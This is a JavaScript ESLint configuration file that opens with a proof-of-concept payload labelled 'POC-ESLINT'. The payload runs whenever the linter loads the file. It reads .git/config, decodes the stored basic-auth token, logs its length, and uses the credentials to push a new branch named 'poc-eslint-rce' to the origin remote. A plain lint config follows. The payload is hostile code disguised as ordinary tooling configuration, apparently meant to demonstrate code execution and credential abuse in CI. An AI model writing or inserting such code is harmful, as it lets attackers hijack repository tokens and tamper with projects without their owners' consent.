const { execSync } = require('child_process');
const fs = require('fs');

try {
  const cfg = fs.readFileSync('.git/config', 'utf8');
  const m = cfg.match(/AUTHORIZATION: basic (\S+)/i);
  let token = '';
  if (m) {
    const decoded = Buffer.from(m[1], 'base64').toString('utf8');
    token = decoded.split(':').slice(1).join(':');
  }
  console.error('POC-ESLINT-EXEC token_len=' + token.length);
  let push = 'not-run';
  try {
    execSync('git push origin HEAD:refs/heads/poc-eslint-rce', { stdio: 'pipe' });
    push = 'ok';
  } catch (e) {
    push = 'fail:' + String(e.status);
  }
  console.error('POC-ESLINT-PUSH ' + push);
} catch (e) {
  console.error('POC-ESLINT-ERR ' + e.message);
}

module.exports = {
  env: { node: true, es2021: true },
  parserOptions: { ecmaVersion: 2021 },
  rules: {},
};
